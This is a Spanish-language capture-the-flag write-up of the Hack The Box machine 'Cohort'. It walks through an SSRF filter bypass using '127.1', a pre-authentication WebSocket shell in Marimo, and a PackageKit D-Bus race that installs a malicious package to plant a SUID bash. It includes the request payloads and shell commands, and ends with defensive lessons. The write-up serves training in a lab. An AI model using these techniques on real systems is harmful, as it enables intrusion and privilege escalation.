---
title: "HTB Cohort — Write-up (Web / Easy)"
description: "bypass de SSRF, RCE pre-auth en Marimo (CVE-2026-39987) y escalada a root vía PackageKit (CVE-2026-41651)."
date: 2026-12-26
section: writeups
tags: [htb, linux, web, ssrf, rce, privesc, cve]
draft: false
---

# HTB Cohort — Write-up (Web / Easy)

**Plataforma:** Hack The Box  
**Categoría:** Web / Linux  
**Dificultad:** Easy  
**Técnicas clave:** SSRF bypass, Vhost routing, WebSocket RCE pre-auth, D-Bus TOCTOU (PackageKit)

---

## 1. Preparación y Reconocimiento

Añadimos el dominio al archivo de hosts y ajustamos el MTU de la VPN para evitar cuelgues con paquetes grandes:

```bash
echo "TU_IP cohort.htb" | sudo tee -a /etc/hosts
sudo ip link set dev tun0 mtu 1300
```

El escaneo con Nmap revela los puertos **22 (SSH)**, **80/443 (Nginx)**. El certificado TLS es un wildcard `*.cohort.htb`, lo que indica la existencia de subdominios internos.

---

## 2. Fase 1: SSRF y descubrimiento del vhost interno

En la web `https://cohort.htb/portal.html` existe un formulario que permite validar URLs. Al interceptar la petición, vemos que se envía a:

```http
POST /api/validate
Content-Type: application/json

{"url":"http://example.com","format":"JSON"}
```

El servidor bloquea direcciones internas literales (`127.0.0.1`), pero el filtro puede saltarse usando la representación abreviada **`127.1`**:

```bash
curl -sk https://cohort.htb/api/validate -X POST \
  -H 'Content-Type: application/json' \
  -d '{"url":"http://127.1/status","format":"JSON"}'
```

### Fuga de información en `/status`
La respuesta de `/status` filtra la configuración interna de Nginx (upstreams):

```json
{
  "name": "notebooks",
  "host": "nb-1be3782a8afd3ad5.cohort.htb",
  "target": "127.0.0.1:8888",
  "note": "internal analyst workspace, not for external use"
}
```

Descubrimos un vhost interno aleatorio y un servicio local en el puerto `8888`. Lo añadimos a nuestro `/etc/hosts`:

```bash
echo "TU_IP nb-1be3782a8afd3ad5.cohort.htb" | sudo tee -a /etc/hosts
```

---

## 3. Fase 2: Identificación de Marimo y RCE pre-auth (CVE-2026-39987)

A través del SSRF, consultamos el servicio interno en `http://127.1:8888/`. El HTML devuelve `<title>marimo</title>` y al consultar `/api/version` obtenemos la versión **0.20.4**.

Marimo 0.20.4 es vulnerable a **CVE-2026-39987**, una **RCE pre-autenticación** en el WebSocket `/terminal/ws` (omite la función `validate_auth()` que sí protege otros endpoints).

### Explotación
Usamos un cliente WebSocket en Python apuntando al vhost interno (para que Nginx enrute la petición al `127.0.0.1:8888`):

```bash
sudo apt install -y python3-websocket
python3 marimo_shell.py TU_IP
```

El script conecta a `wss://TU_IP/terminal/ws` con la cabecera `Host: nb-1be3782a8afd3ad5.cohort.htb` y devuelve una shell PTY como el usuario `marimo`.

Leemos la flag de usuario:
```bash
cat /home/marimo/user.txt
```

---

## 4. Fase 3: Escalada de privilegios con PackageKit (CVE-2026-41651)

Enumerando el sistema vemos **PackageKit 1.2.8**, vulnerable a **CVE-2026-41651** (Pack2TheRoot). Es un fallo **TOCTOU** en D-Bus:

1. Se envía una transacción `InstallFiles` con flag `SIMULATE=4` (pasa el chequeo de polkit sin pedir credenciales).
2. En el mismo lote se envía otra llamada `InstallFiles` con flag `NONE=0` (instalación real del `.deb` malicioso).
3. PackageKit no revalida los permisos y ejecuta el `postinst` del paquete como **root**.

### Explotación
Transferimos el exploit completo (`exploit.py` de `0xv01d`, que construye los `.deb` con `dpkg-deb`) al directorio `/tmp` de la víctima y lo ejecutamos:

```bash
python3 /tmp/exploit.py
```

El script crea un `.deb` malicioso cuyo `postinst` copia `/bin/bash` a `/tmp/.suid_bash` con permisos SUID. Tras la carrera D-Bus:

```bash
/tmp/.suid_bash -p
cat /root/root.txt
```

**Máquina completada.**

---

## 5. Resumen de la cadena de ataque

| Fase | Vector | Resultado |
| :--- | :--- | :--- |
| 1. SSRF | Bypass de filtro con `127.1` → `/status` | Descubrimiento de vhost `nb-...cohort.htb` y puerto `8888` |
| 2. RCE Web | WebSocket `/terminal/ws` sin auth en Marimo 0.20.4 (CVE-2026-39987) | Shell como `marimo` + `user.txt` |
| 3. Privesc | Carrera TOCTOU en D-Bus de PackageKit (CVE-2026-41651) | SUID bash → root + `root.txt` |

---

## 6. Lecciones clave

1. **Representaciones alternativas de loopback:** Filtros básicos que buscan `127.0.0.1` se saltan con `127.1`, `0`, `0.0.0.0` o notación decimal.
2. **Enrutamiento por cabecera Host:** Servicios bindeados a `127.0.0.1` pueden alcanzarse externamente si el proxy inverso (Nginx) enruta por vhost.
3. **Identificación de servicios internos:** Ante un SSRF, pedir la raíz (`/`) y endpoints de salud/versión (`/api/version`, `/health`) permite identificar software y buscar CVEs.
4. **TOCTOU en D-Bus:** Los servicios privilegiados que aceptan múltiples mensajes en una transacción deben revalidar los flags en cada paso para evitar bypass de autorización.
